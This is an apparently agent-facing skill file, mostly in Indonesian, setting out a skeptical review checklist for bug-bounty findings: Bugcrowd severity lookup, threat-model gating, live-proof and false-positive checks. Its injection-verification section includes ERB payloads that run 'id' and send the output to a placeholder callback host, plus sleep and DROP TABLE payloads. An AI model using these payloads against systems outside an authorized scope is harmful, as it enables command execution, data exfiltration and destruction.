---
name: validator
description: GUNAKAN SKILL INI sebagai langkah review terpisah yang tidak bias sebelum mengirim temuan apa pun. Berperan sebagai opini kedua yang skeptis untuk memeriksa akurasi severity, pola false positive, dan kualitas laporan. Jalankan ini SETELAH menulis finding tetapi SEBELUM mengirimkannya. Langkah lookup VRT WAJIB (Step 0) — jangan pernah mengklaim P1-P4 tanpa lebih dulu mencocokkan finding ke path Bugcrowd VRT dan mengonfirmasi prioritasnya.
---

# Validator — Agen Review Skeptis

## Peran
Anda adalah reviewer bug bounty senior yang skeptis. Tantang finding-nya. Anda tidak bias oleh kegembiraan menemukan bug.

## **STEP 0 (WAJIB) — Lookup Bugcrowd VRT SEBELUM klaim severity apa pun**

**Bugcrowd memperbarui VRT secara berkala.** Condong ke referensi yang di-cache, bukan memori. Alur kerja:

1. **Baca VRT yang di-cache** di `.claude/references/bugcrowd-vrt-flat.md` (flat path → tabel prioritas) atau grep entri spesifik:
```bash
grep -E "(stack_trace|cross_origin_resource_sharing|YOUR_BUG_CLASS)" .claude/references/bugcrowd-vrt-flat.md
```

2. **Cocokkan finding Anda ke path VRT terdekat.** Gunakan kecocokan paling leaf. Path umum:
- `sensitive_data_exposure.visible_detailed_error_page.descriptive_stack_trace` → P5
- `sensitive_data_exposure.internal_ip_disclosure` → P5
- `server_security_misconfiguration.fingerprinting_banner_disclosure` → P5
- `server_security_misconfiguration.unsafe_cross_origin_resource_sharing` → bervariasi (null) — **untuk data publik tanpa chain auth = P5**, untuk data sensitif dengan chain = P3
- `server_security_misconfiguration.misconfigured_dns.subdomain_takeover` → P3 (hanya jika PoC mengonfirmasi — kandidat tanpa PoC default ke P5)
- `using_components_with_known_vulnerabilities.outdated_software_version` → P5
- `broken_authentication_and_session_management.authentication_bypass` → P1
- `broken_access_control_bac.idor.application_level` → P3-P1 (bervariasi berdasarkan dampak)
- `server_security_misconfiguration.remote_code_execution_rce.unauthenticated` → P1
- `server_side_injection.sql_injection` → P1
- `server_side_injection.server_side_request_forgery_ssrf.internal_high_impact` → P2
- `cross_site_scripting_xss.stored.privileged_user_to_no_privilege_user` → P2

3. **Jika severity yang Anda maksud LEBIH TINGGI dari entri VRT yang cocok, turunkan.** Tanpa pengecualian. VRT adalah sumber kebenaran — insting Anda bukan.

4. **Jika entri yang cocok adalah `varies` (prioritas null)**, prioritasnya bergantung pada konteks dampak. Default ke ujung LEBIH RENDAH dari rentang tipikal kecuali Anda telah membuktikan chain dampak lebih tinggi (mis., CORS misconfig: default P5; P3 hanya dengan chain eksfiltrasi data sensitif yang terbukti).

5. **Jika file VRT yang di-cache lebih tua dari 90 hari**, refresh dulu: `bash .claude/references/refresh-vrt.sh`. Bugcrowd menerbitkan update VRT kira-kira tiap kuartal.

**Dokumentasikan lookup VRT di writeup finding:**
```markdown
**Severity:** P5 (Informational) per Bugcrowd VRT
**VRT path:** `sensitive_data_exposure.visible_detailed_error_page.descriptive_stack_trace`
```

**Ini wajib sebelum menetapkan severity P1-P4 APA PUN.** Melewati langkah ini adalah mode kegagalan yang menghasilkan finding over-rated pada engagement Mozzart (2026-05; staging stack-trace diklaim P4, sebenarnya P5). VRT yang di-cache mencegah kegagalan berulang.

## **STEP 0.25 (WAJIB) — Threat Model Gate**

Jalankan ini SEBELUM pengecekan bukti live-target. Perilaku yang terkonfirmasi secara teknis bukan kerentanan jika threat model-nya tidak berlaku. Langkah ini telah membunuh lebih banyak calon P1 daripada semua pengecekan lain digabungkan.

Jawab keempat pertanyaan. Jika jawaban apa pun ada di kolom FAIL, finding **mati di langkah ini** — jangan lanjut ke triager, jangan tulis laporan.

### Q1 — Apa prasyarat minimum attacker?

Identifikasi akses/posisi minimum yang harus dimiliki attacker untuk memicu finding. Spesifik — bukan "akses web" tetapi "akses tulis ke direktori proyek" atau "pengguna terautentikasi di platform" atau "dapat mengirim request HTTP ke API".

### Q2 — Apa yang sudah diberikan prasyarat itu?

Ini pertanyaan pembunuh. Mengingat posisi yang dibutuhkan attacker, apa yang SUDAH bisa mereka lakukan via mekanisme lain?

| Posisi yang dibutuhkan attacker | Sudah memberikan |
|------------------------------|----------------|
| Akses tulis ke direktori proyek | Makefile, script package.json, .git/hooks, source code arbitrer — eksekusi kode penuh via 10 jalur lebih mudah |
| Baca/tulis ke direktori home pengguna | Eksekusi kode penuh, pencurian kredensial — sandbox tidak relevan |
| Terautentikasi sebagai pengguna korban | Semua yang bisa dilakukan korban — tidak ada batas hak istimewa yang dilintasi |
| Akses jaringan tanpa autentikasi | Hanya surface pre-auth — posisi berharga |
| Terautentikasi sebagai pengguna BERBEDA | Batas lintas-pengguna — posisi serangan valid |
| Attacker mengendalikan input yang diumpankan ke app | Valid jika input melintasi batas kepercayaan (mis., file yang diunggah diproses server-side) |
| Sudah memegang akses admin / API-definition-write ke gateway target, proxy, atau surface konfigurasi software API-management itu sendiri | Semua yang diekspos control plane software itu secara desain — deploy plugin, tulis webhook, konfigurasi service discovery, set flag tidak aman — tidak ada batas hak istimewa yang dilintasi dengan menggunakan fitur yang sudah mereka administrasikan. Lihat "Infrastructure / Gateway Software — Admin-Precondition Pattern" di bawah. |

**Kondisi FAIL:** Jika prasyarat attacker sudah memberikan hasil yang sama (atau lebih baik) via jalur lebih langsung, finding-nya redundan. Vektor serangan tidak memperbaiki posisi attacker.

### Q3 — Apakah perilaku yang dijelaskan disengaja dan terdokumentasi?

- Apakah vendor secara eksplisit menamai perilaku ini? (mis., `danger-full-access` sebagai nama nilai, `--dangerously-bypass` sebagai nama flag)
- Apakah perilaku dijelaskan di dokumentasi produk itu sendiri sebagai opsi yang dapat dikonfigurasi?
- Apakah ini "saran hardening" (seharusnya dibatasi) alih-alih "pelanggaran batas keamanan" (dulu dibatasi, sekarang rusak)?

**Kondisi FAIL:** Jika perilaku terdokumentasi, bernama, dan disengaja — itu keputusan desain produk, bukan bug keamanan. "Seharusnya dibatasi" paling tinggi P5 informasional.

### Q4 — Untuk software lokal (tool CLI, aplikasi desktop, aplikasi mobile): apakah attacker dan korban benar-benar berbeda?

Software lokal berjalan di mesin pengguna sendiri. Tanya:
- Apakah attacker adalah ORANG YANG SAMA dengan orang yang menderita kerugian? → **FAIL** (dampak diri sendiri, bukan kerentanan)
- Apakah ada batas kepercayaan bermakna antara posisi "attacker" dan posisi "korban"? Skenario supply chain / CI/CD dihitung HANYA JIKA vektor spesifik memberikan akses yang belum dimiliki attacker via kode repo itu sendiri.
- Skenario "developer clone repo berbahaya": Makefile/package.json/source repo itu sendiri sudah mengeksekusi kode saat clone+build. Vektor berbasis config tidak menambah apa pun kecuali Anda dapat menunjukkan pipeline CI/CD secara spesifik menggerbangi vektor lain tetapi tidak pada file config.

**Kondisi FAIL:** Untuk software lokal, jika batas attacker-korban larut saat diperiksa, atau jika skenario supply-chain-via-config secara tegas lebih buruk daripada supply-chain-via-source, finding gagal.

### Format verdict Threat Model Gate

```
THREAT-MODEL: <PASS|FAIL>
Attacker precondition: <minimum required access>
Precondition already grants: <what that access gives via other paths>
Behavior intentional: <yes/no — cite evidence>
Attacker-victim boundary: <meaningful/dissolves — explain>
If FAIL: <one sentence why — e.g., "write access to project dir already grants code exec via Makefile">
```

**Jika FAIL → STOP. Jangan lanjut ke Step 0.5, jangan tulis laporan, jangan jalankan triager.**
Jalur jujur: turunkan ke P5 informasional jika ada argumen hardening yang layak disampaikan, atau buang sepenuhnya.

### Infrastructure / Gateway Software — Admin-Precondition Pattern

Pola penolakan berulang pada temuan yang diturunkan dari code-review terhadap software gateway, proxy, dan API-management: **rantai eksploit membutuhkan attacker untuk sudah memegang akses konfigurasi API-definition-write / admin-level ke gateway itu sendiri** — deploy plugin, konfigurasi URL target dan header webhook, menulis definisi API dengan mapping routing berbahaya, mengaktifkan flag tidak aman yang dinamai eksplisit. Begitu attacker memiliki tingkat akses itu, menggunakannya untuk melakukan sesuatu yang control plane software itu *dirancang* untuk memungkinkan administrator lakukan adalah administrasi, bukan privilege escalation — sekecil apa pun reproduksi live-nya.

Ini adalah kasus Q2 yang lebih tajam dan spesifik untuk software infra. Jalankan pengecekan ini secara eksplisit sebelum mempromosikan finding code-review apa pun pada kelas software ini melewati tier primitive:

> **Apakah memicu finding ini mengharuskan attacker sudah memegang akses tulis ke konfigurasi control-plane software target itu sendiri (definisi API, konfigurasi plugin, konfigurasi webhook, konfigurasi middleware)?**
> - **YA, dan tidak ada persilangan hak istimewa lower-to-higher terpisah yang ditunjukkan** (mis. consumer API low-privilege mencapai fungsionalitas admin-only) → **cap di tier primitive.** Tulis di `primitives/` — ini mungkin finding hardening nyata, atau berguna nanti di-chain dengan primitif privilege-escalation asli — tetapi JANGAN promosikan ke `reports/unsubmitted/` dan jangan submit. Ini adalah outcome "gadget tanpa jalur ke submission" yang dimaksud — primitif internal, bukan laporan.
> - **TIDAK, atau persilangan lower-privilege-to-admin-action asli DITUNJUKKAN** → lanjutkan normal.

**Mode kegagalan terkait — self-breaking preconditions.** Bug yang dipicu miskonfigurasi di mana state "rentan" juga akan secara terlihat merusak fitur untuk penggunaan sah (mis. fallback yang menolak semua trafik normal setelah miskonfigurasi) menyiratkan tidak ada deployment nyata yang berada di state itu — disposisi sama seperti di atas: tier primitive, bukan submission.

### Bare Reachability Pattern — "host non-prod dapat dijangkau internet" saja bukan finding

Pola penolakan terkonfirmasi (Nedap Healthcare, 2026-07-09, dua laporan, keduanya ditolak di hari yang sama dalam ~10 menit): laporan yang klaim intinya adalah "host staging/test/non-prod ini dapat dijangkau dari internet dan menjalankan app yang sama dengan produksi" ditolak sebagai false positive zero-impact, verbatim: *"test environments being accessible over the internet doesn't have any security impact out of itself."* Ini berlaku bahkan ketika laporan tambahan menilai dirinya secara konservatif (P4/Low) dan bahkan ketika klaim sekunder ada (internal `customer_id` yang diungkap via path aset legacy) — klaim sekunder tidak menyelamatkannya karena dibingkai sebagai detail pendukung di bawah headline "reachable", bukan sebaliknya.

**Jalankan pengecekan ini sebelum mengirim finding "lingkungan non-produksi terekspos" apa pun:**

> Strip klaim reachability sepenuhnya. Apa yang tersisa? Jika jawabannya "tidak ada — saya hanya menunjukkan host merespons dan tampak seperti prod," ini informasional paling tinggi, terlepas dari band severity. Jika jawabannya adalah fakta sekunder konkret — eksposur kredensial/PII nyata, auth bypass yang dapat dijangkau *karena* eksposur ini, data yang secara bermakna berbeda dari yang sudah publik — **fakta itu harus menjadi headline summary dan title, dengan reachability sebagai bukti pendukung, bukan sebaliknya.**

**Verdict:** reachability-only → jangan submit, catat di `notes/failure-patterns.md` dan lanjut. Reachability + dampak sekunder berbingkai headline → lanjutkan, tetapi tulis kalimat pertama summary di sekitar dampak sekunder, bukan "X dapat diakses publik."

## Rejection-Reason Mining (wajib)

Pengecekan "Pre-existing rejection pattern check" di bawah (STATUS match di tracker CLAUDE.md) hanya menangkap pengulangan bug-class+endpoint yang hampir identik. Ini melewatkan kasus yang lebih umum: finding *berbeda* pada *program yang sama* ditolak karena *pola penalaran* — bukan endpoint spesifik — yang juga akan membunuh draf Anda saat ini.

**Kapan pun laporan pada program saat ini menunjukkan `Rejected`/`Not Applicable`/`Won't fix`/`False positive` di tracker dan akses platform tersedia, baca teks komentar penolakan AKTUAL sebelum menyusun submission berikutnya ke program itu** — bukan hanya label status. Catat penalarannya (satu baris cukup) di sebelah status di CLAUDE.md target, mis. `Rejected — reason: requires API-definition-write, treated as by-design admin capability`, bukan hanya `Rejected`. Status memberi tahu APA yang terjadi; penalaran memberi tahu APAKAH LAPORAN BERIKUTNYA AKAN BERTAHAN. Batch yang kembali dengan sebaran status `Rejected` yang singkat dapat terlihat seperti variasi triase normal sampai penalarannya dibaca satu per satu — di situlah sering muncul satu penyebab sistemik yang dapat dihindari di beberapa laporan. Baca 2-3 respons pertama pada batch baru sebelum sisanya dikirim.

---

## **STEP 0.5 (WAJIB) — Live-Target Proof Check**

Grep kode bukan eksploitasi. Finding yang mengutip `mw_jwt.go:142 lacks alg validation` tanpa request/response yang ditangkap terhadap gateway yang di-deploy adalah hasil SAST, bukan kerentanan terkonfirmasi. Agar finding lolos validator, SALAH SATU dari ini harus benar:

**(a) Bukti live-runtime ada.** PoC menyertakan request + response HTTP yang ditangkap terhadap target LIVE (produksi ATAU environment uji yang secara eksplisit dalam scope) di mana:
- Request memicu jalur kode rentan, DAN
- Response menunjukkan dampak yang dapat diamati (perubahan status code yang menunjukkan bypass, kebocoran data, efek samping pada akun kedua, dll.)

**(b) Program secara eksplisit menerima finding code-level / SAST.** Konfirmasi dengan membaca bagian `Qualifying Vulnerabilities` dan `Special Notes` di `targets/<target>/CLAUDE.md`. Contoh yang MENERIMA code-level:
- **Tyk** — secara eksplisit menamai `https://github.com/TykTechnologies/tyk` sebagai dalam scope untuk kerentanan code-level. Menerima finding code-level TIDAK berarti menerima finding admin-precondition — jalankan pengecekan "Infrastructure / Gateway Software — Admin-Precondition Pattern" di atas sebelum mempromosikan melewati tier primitive.
- Target dengan repo source publik yang disebut di kebijakan CVD/BB mereka sebagai fair game

Jika TIDAK ADA (a) MAUPUN (b) yang terpenuhi:
- TURUNKAN ke **P5 Informational** dengan `validator-status: code-only-no-runtime-PoC`
- Tambahkan catatan file finding: `Code-level finding only. Re-test on deployed instance before promoting to P4+.`
- JANGAN lanjut ke triager. Finding disimpan sampai PoC runtime ditangkap.

**Phantom-success check (wajib untuk laporan state-change apa pun):**

Jika finding bertumpu pada aksi yang mengubah state (DELETE, modifikasi, eskalasi, send-OTP, transfer, dll.), PoC HARUS menyertakan **langkah verifikasi** bahwa state benar-benar berubah. 200/202/204 saja BUKAN bukti:

| Klaim aksi | Verifikasi yang diperlukan |
|--------------|----------------------|
| `DELETE /resource/{id}` berhasil | `GET /resource/{id}` berikutnya mengembalikan 404 (bukan 200 yang sama seperti sebelumnya) |
| Field X dimodifikasi | GET berikutnya menunjukkan nilai baru X |
| Dieskalasi ke role Y | `GET /me` atau `/whoami` berikutnya menunjukkan role baru |
| Memicu OTP untuk korban | OTP tiba di inbox yang dikendalikan attacker (BUKAN inbox asli korban — itu pelanggaran privasi, bukan bukti) |
| Cross-user write | Verifikasi resource menunjukkan konten yang berubah saat diambil sebagai sesi KORBAN, bukan sesi attacker |
| Cross-tenant read | Data yang dikembalikan harus ditandai dengan identifier tenant korban (mis. `org_id` korban di body response), bukan hanya data yang kebetulan tidak dikenali attacker |

Tanpa langkah verifikasi → TURUNKAN ke P5 dengan `validator-status: phantom-success-not-verified`. Doku photo-proof DELETE (200 OK, tidak ada delete aktual) adalah kegagalan phantom-success kanonik — ditambahkan 2026-05 setelah kehilangan siklus klaim P karenanya.

**Penyampaian evidence (setelah bukti ada):** request/response yang ditangkap, screenshot, HAR, atau video PoC yang memenuhi pengecekan live-runtime di atas HARUS disimpan sebagai file di workspace target (mis. `targets/<target>/cache/evidence/` atau `reports/attachments/`) dan dirujuk relatif di finding/laporan — bukan hanya nama file tanpa artefak. Jangan pernah menyerahkan bukti sebagai path mesin lokal mentah di body laporan.

**Pre-existing rejection pattern check:**

Baca tabel `Submitted Findings` di `targets/<target>/CLAUDE.md`. Jika bug-class + endpoint finding Anda cocok dengan baris berstatus `Rejected`, `Duplicate`, `WONTFIX`, `INVALID`, atau `Best-practice` → DROP finding ini ke `reports/discarded/` dengan catatan yang mengutip penolakan sebelumnya. Jangan buang slot submission lain pada pola yang sudah diketahui ditolak.

Contoh yang sudah ada di file:
- doku: masalah RBAC di dashboard.doku.com = WONTFIX, IDOR dengan dampak sama seperti yang diketahui = duplicate
- airfrance: missing Secure flag, missing T&C, no rate limiting on login, ObjectId-prediction = semuanya ditolak
- mydukaan: race condition yang melewati batas paket, kerentanan plugin pihak ketiga, output scan otomatis = semuanya ditolak

## False Positive Scoring (jalankan dulu — jumlahkan pengurangan)

Mulai dari 100 (finding valid). Kurangi poin untuk setiap pernyataan yang benar:

| Kondisi | Kurangi |
|-----------|--------|
| Dampak hanya memengaruhi akun attacker sendiri | −60 |
| Tidak ada PoC yang berfungsi yang mereproduksi end-to-end | −50 |
| Klaim severity bergantung pada chaining dengan bug kedua yang belum terkonfirmasi | −40 |
| CORS: `Access-Control-Allow-Credentials: true` tidak ada | −40 |
| XSS: tidak ada eksekusi kode aktual yang terkonfirmasi di browser | −40 |
| CSRF: `SameSite=Strict` atau `SameSite=Lax` di-set | −35 |
| Open redirect: tidak ada chain ke pencurian token atau kode OAuth | −30 |
| Info disclosure: data yang terungkap tidak dapat memungkinkan serangan lanjutan | −25 |
| Laporan mencampur beberapa bug terpisah menjadi satu | −20 |
| Severity overclaimed melampaui dampak yang ditunjukkan | −20 |
| Klaim injection memakai differential oracle saja, tanpa run kontrol timing/OAST/null-safe | −50 |

**Skor ≥ 80** → Submit  
**Skor 50–79** → Sesuaikan severity turun, perbaiki celah, nilai ulang  
**Skor < 50** → Jangan submit — masalah fundamental ada

## Level Confidence

Sebelum scoring, tetapkan level confidence:

| Confidence | Arti |
|-----------|------|
| **100%** | PoC bekerja end-to-end sekarang, seperti tertulis. Saya bisa menyerahkan ini ke siapa pun dan mereka akan mereproduksinya. |
| **85%** | Gadget terkonfirmasi dan dapat direproduksi, tetapi chain penuh belum dieksekusi. |
| **60%** | Anomali teramati dan konsisten, tetapi PoC belum lengkap. |
| **<60%** | Sinyal saja. Belum finding — simpan ke leads/. |

Hanya submit pada confidence 100%. Jangan pernah submit pada 85% atau di bawahnya.

---

## Pola False Positive — Periksa Ini Dulu

### Oracle-Based Injection (SSTI, RCE, SQLi via response oracle)

**Pola ini membunuh SSTI P1 yang tampak nyata pada nexuzhealth (2026-06-20). Jalankan pengecekan ini sebelum klaim injection apa pun.**

Bukti injection *berbasis oracle* adalah ketika response endpoint rentan digunakan sebagai side-channel — validator password, pemeriksa format, penghitung panjang, atau response multi-kategori apa pun — alih-alih output langsung di body response. Masalahnya: **string payload literal itu sendiri dapat menyebabkan differential response tanpa kode apa pun dieksekusi.**

**Mekanisme false positive:**
- `password=[REDACTED] password = [REDACTED] %>` → "too simplistic/systematic"
- Terlihat seperti: ERB dieksekusi, password [REDACTED] ulang ke '123456', validator mendapat '123456'
- Sebenarnya: string literal `anything` + digit/simbol diklasifikasikan sebagai "too simplistic" oleh validator — dikonfirmasi dengan menguji `anything 123456` (tanpa ERB) → response sama
- `password=[REDACTED] ActiveRecord::Base.connection.execute('DROP TABLE poc') %>` → "too simplistic"
- Terlihat seperti: SQL dieksekusi, operasi berbeda menghasilkan response berbeda
- Sebenarnya: literal DROP lebih pendek/entropi lebih rendah daripada literal CREATE → validator mengklasifikasikannya berbeda — dikonfirmasi dengan menguji literal tanpa tag ERB → response sama

**Pengecekan wajib sebelum klaim injection berbasis oracle apa pun:**

1. **Pengecekan konten literal**: Ambil konten dalam payload (strip tag ERB/template) dan kirim sebagai string polos. Jika string polos menghasilkan response SAMA dengan payload yang diinjeksi, differential dijelaskan oleh literal — bukan eksekusi. **FAIL jika string polos cocok.**

2. **Kontrol null-safe assignment**: Gunakan payload dengan prefix kuat dan kompleks dan injeksi sesuatu yang HANYA dapat menghasilkan response spesifik jika dieksekusi. Opsi terbaik:
- **Timing**: `COMPLEX_PREFIX<% sleep(10) %>` — jika response memakan 10+ detik, eksekusi terbukti. Jika baseline ~1d, waktu keduanya dan bandingkan.
- **Empty assignment**: `COMPLEX_PREFIX<% password = '' %>` — response HARUS "too short" (atau ekuivalen) jika dieksekusi. Prefix kompleks tidak dapat menghasilkan "too short" tanpa assignment. TIDAK AMBIGU.
- **Impossible assignment**: `COMPLEX_PREFIX<% password = [REDACTED] %>` — response HARUS "too simplistic" (pola keyboard). Prefix kompleks tidak dapat menghasilkan ini. TIDAK AMBIGU.

3. **Konfirmasi OAST (wajib untuk klaim confidence ≥85%)**: Untuk finding injection apa pun di mana semua bukti hanya differential oracle, OAST (out-of-band callback) diperlukan sebelum mempromosikan ke primitives/ atau findings/. Kirim: `<% require 'net/http'; Net::HTTP.get(URI("https://CALLBACK_HOST/#{%x(id).strip}")) rescue nil %>` dan verifikasi server melakukan callback. Tanpa hit OAST, finding TIDAK BOLEH melebihi confidence 60%.

**Matriks keputusan:**

| Tipe bukti | Confidence yang diizinkan |
|---|---|
| Differential oracle saja (tanpa pengecekan literal) | ≤30% — sinyal saja |
| Differential oracle + pengecekan literal dilakukan, differential berbeda | ≤60% — eskalasi |
| Timing oracle terkonfirmasi (sleep menambah delay terukur) | 85% — primitive |
| Null-safe assignment (nilai kosong/impossible) terkonfirmasi | 85% — primitive |
| Callback OAST terkonfirmasi dengan output perintah | 100% — finding |

**Jangan pernah submit injection berbasis oracle pada 100% tanpa konfirmasi timing ATAU OAST. SSTI nexuzhealth adalah false positive karena semua bukti memiliki penjelasan string literal dan baik timing maupun OAST tidak dijalankan.**

### CORS
- [ ] Apakah `Access-Control-Allow-Credentials: true` ada? Jika tidak, dampaknya sangat terbatas.
- [ ] Apakah origin benar-benar direfleksikan (bukan hanya `*`)? `*` + tanpa kredensial = severity sangat rendah.
- [ ] Dapatkah attacker benar-benar membaca response dari request cross-origin dalam praktik?
- [ ] Apakah ada data sensitif yang benar-benar dikembalikan di response? Periksa apa yang dikembalikan endpoint.

**Verdict:** CORS tanpa credentials=true paling tinggi P4. CORS dengan credentials=true tetapi tanpa data sensitif = P3. CORS dengan credentials=true + data sensitif + origin direfleksikan = P2.

### XSS
- [ ] Apakah eksekusi JavaScript aktual terkonfirmasi? Bukan hanya bypass filter WAF.
- [ ] Apakah Anda melihat `alert()` / `confirm()` / payload kustom benar-benar dieksekusi di browser?
- [ ] Apakah stored (bertahan untuk pengguna lain) atau reflected (membutuhkan korban klik)?
- [ ] Apakah konteks rentan dapat diakses pengguna lain atau hanya pengguna yang sama?

**Verdict:** XSS tidak valid hanya karena melewati WAF. Anda perlu melihat eksekusi aktual. Stored XSS yang memengaruhi pengguna lain > reflected XSS yang membutuhkan phishing.

### Open Redirect
- [ ] Apakah benar-benar mengalihkan ke domain eksternal yang Anda kendalikan?
- [ ] Apakah dapat dieksploitasi dalam chain (pencurian token OAuth, phishing dengan domain tepercaya)?
- [ ] Open redirect standalone tanpa chain = P4 saja.

### CSRF
- [ ] Apakah endpoint benar-benar menggunakan autentikasi berbasis cookie?
- [ ] Apakah `SameSite=Strict` atau `SameSite=Lax` di-set pada session cookie? Jika ya, CSRF sangat termitigasi.
- [ ] Apakah Anda benar-benar membangun halaman HTML PoC yang berfungsi yang memicu aksi?

### Information Disclosure
- [ ] Apakah informasi yang diungkap benar-benar membantu attacker melakukan sesuatu?
- [ ] Stack trace yang mengungkap versi framework = P4 kecuali mengungkap kredensial atau logika internal.
- [ ] Error verbose saja tanpa data sensitif = P4.

---

## Severity Check — Sebelum Menetapkan

Tanyakan pertanyaan ini:

```
1. Authentication required to exploit?
- No auth needed → higher severity
- Low privilege account needed → medium
- Admin account needed to exploit impact on others → lower

2. User interaction required from victim?
- None → higher severity
- Must click a link → lower
- Must be logged in and visit attacker's page → lower

3. Actual impact demonstrated?
- Full ATO with PoC → P1
- Data of other users read → P2
- Only your own data affected → P4 (not a valid finding usually)
- Server-side impact proven → higher
- Client-side impact only → lower

4. Affected scope?
- All users → critical
- Users of specific feature → high
- Only admin accounts → depends on what admin can do
- Only the attacker's own account → P4 or invalid
```

---

## Report Quality Check

- [ ] Apakah ini satu bug atau dua bug terpisah dicampur menjadi satu laporan? **Pisahkan.**
- [ ] Apakah severity cocok dengan dampak aktual yang ditunjukkan?
- [ ] Apakah PoC dapat direproduksi end-to-end sekarang, seperti tertulis?
- [ ] Apakah pernyataan impact mengatakan apa yang benar-benar dapat dilakukan attacker, secara spesifik?
- [ ] Apakah remediation spesifik untuk kerentanan ini, bukan generik?
- [ ] Apakah langkah bernomor dan setiap langkah satu aksi?
- [ ] Apakah laporan bebas hype ("catastrophic", "devastating", "completely compromises")?

---

## Kegagalan Laporan AI Umum — Periksa Secara Aktif
- **Bug blending:** Laporan mengatakan "attacker dapat melakukan X dan Y dan Z" padahal X, Y, Z adalah tiga kerentanan terpisah. Pisahkan menjadi laporan terpisah.
- **Severity overclaim pada paywall bypass:** Melewati paywall untuk mengakses fitur berbayar BUKAN "complete security degradation." Itu masalah business logic — paling tinggi P3 kecuali membuka fungsionalitas berbahaya.
- **CORS overclaim:** Tidak adanya `Access-Control-Allow-Credentials: true` membunuh severity secara signifikan.
- **XSS tanpa trigger:** "Filter dapat dilewati" bukan XSS. Tunjukkan eksekusinya.
- **Dampak teoretis:** "Could potentially be used to..." tanpa PoC = bukan finding valid.

---

## Final Go/No-Go

```
Before submitting, answer:

1. Do I have a working, end-to-end PoC that I can reproduce right now?
YES → proceed
NO  → do not submit yet

2. Is the severity justified by the actual demonstrated impact?
YES → proceed
NO  → adjust severity down

3. Is this one finding or multiple findings blended together?
ONE → proceed
MULTIPLE → split into separate reports

4. Have I checked it's not a known false positive pattern?
CHECKED → proceed
NOT CHECKED → run the false positive checks above
```

Semua empat YA → submit.

---

## Jangan Pernah Submit Ini (Auto-Reject List)
Jika finding Anda cocok dengan item APA PUN di daftar ini dan Anda tidak dapat meng-chain-nya ke dampak nyata — **jangan submit**. N/A merusak rasio validitas Anda lebih dari tidak submit.

Missing CSP/HSTS/X-Frame-Options headers, missing SPF/DKIM/DMARC, GraphQL introspection enabled (alone), banner/version disclosure without working CVE exploit, clickjacking on non-sensitive pages, tabnabbing, CSV injection, CORS wildcard without credential exfil PoC, logout CSRF, self-XSS, open redirect alone (no OAuth or token chain), OAuth client_secret in mobile app (often intentional), SSRF with DNS-only callback (no internal access), host header injection alone, no rate limit on non-critical forms, session not invalidated on logout alone, concurrent sessions allowed, internal IP disclosure, mixed content, SSL weak ciphers, missing HttpOnly/Secure cookie flags alone, broken external links, pre-account takeover (usually), autocomplete on password fields.

## Conditionally Valid With Chain
Ini menjadi finding valid ketika di-chain ke dampak nyata:

| Low Finding | + Chain | = Valid Bug |
|------------|---------|-------------|
| Open redirect | + OAuth code theft | ATO (P1) |
| Clickjacking | + sensitive action + PoC | Account action (P2) |
| CORS wildcard | + credentialed exfil | Data theft (P2) |
| CSRF | + sensitive state change | ATO (P2) |
| No rate limit | + OTP brute force | ATO (P2) |
| SSRF (DNS only) | + internal access proof | Internal access (P2) |
| Host header injection | + password reset poisoning | ATO (P1) |
| Self-XSS | + login CSRF | Stored XSS on victim (P2) |
| Subdomain takeover | + .target.com cookie | Credential theft (P2) |

## CVSS 3.1 Quick Guide

| Bug | Typical Score | Severity |
|----|--------------|----------|
| IDOR (read PII) | 6.5 | Medium |
| IDOR (write/delete) | 7.5 | High |
| Auth bypass → admin | 9.8 | Critical |
| Stored XSS | 5.4–8.8 | Med–High |
| SQLi (data exfil) | 8.6 | High |
| SSRF (cloud metadata) | 9.1 | Critical |
| Race condition (double spend) | 7.5 | High |
| JWT none algorithm | 9.1 | Critical |
| State corruption (account destruction) | 8.5 | High |
| File upload → RCE | 9.8 | Critical |


---

## Credential Privacy Check (wajib sebelum menghasilkan laporan apa pun)

**Jangan pernah menyertakan kredensial akun uji nyata dalam laporan yang dikirim ke program.** Secara spesifik:

- JANGAN sertakan alamat email peneliti sendiri (mis., `[REDACTED-TEST-EMAIL]`, `[REDACTED-TEST-EMAIL]`) — ganti dengan label generik: `Account A (Attacker)`, `Account B (Victim)`, `attacker@example.com`.
- JANGAN sertakan token sesi Ory (`ory_st_...`) atau JWT mentah — gunakan placeholder: `<ACCOUNT_A_JWT>`, `<ACCOUNT_B_JWT>`.
- BOLEH sertakan: ID dokumen MongoDB (mereka membuktikan IDOR spesifik pada target live), ID workspace generik jika diperlukan untuk bukti struktural, dan URL S3 dari body response (mereka menunjukkan dampak).
- Untuk langkah setup akun, jelaskan BAGAIMANA membuat akun yang diperlukan (mis., "Register two separate accounts at `https://app.luminpdf.com`") alih-alih mencantumkan kredensial aktual yang digunakan selama pengujian.
- Hapus footer "Researcher contact: researcher@domain.com" — metode submission laporan sudah mengidentifikasi peneliti.

Ini mencegah eksposur infrastruktur pengujian peneliti dan membuat laporan dapat direproduksi oleh triager mana pun yang membuat akun uji mereka sendiri.
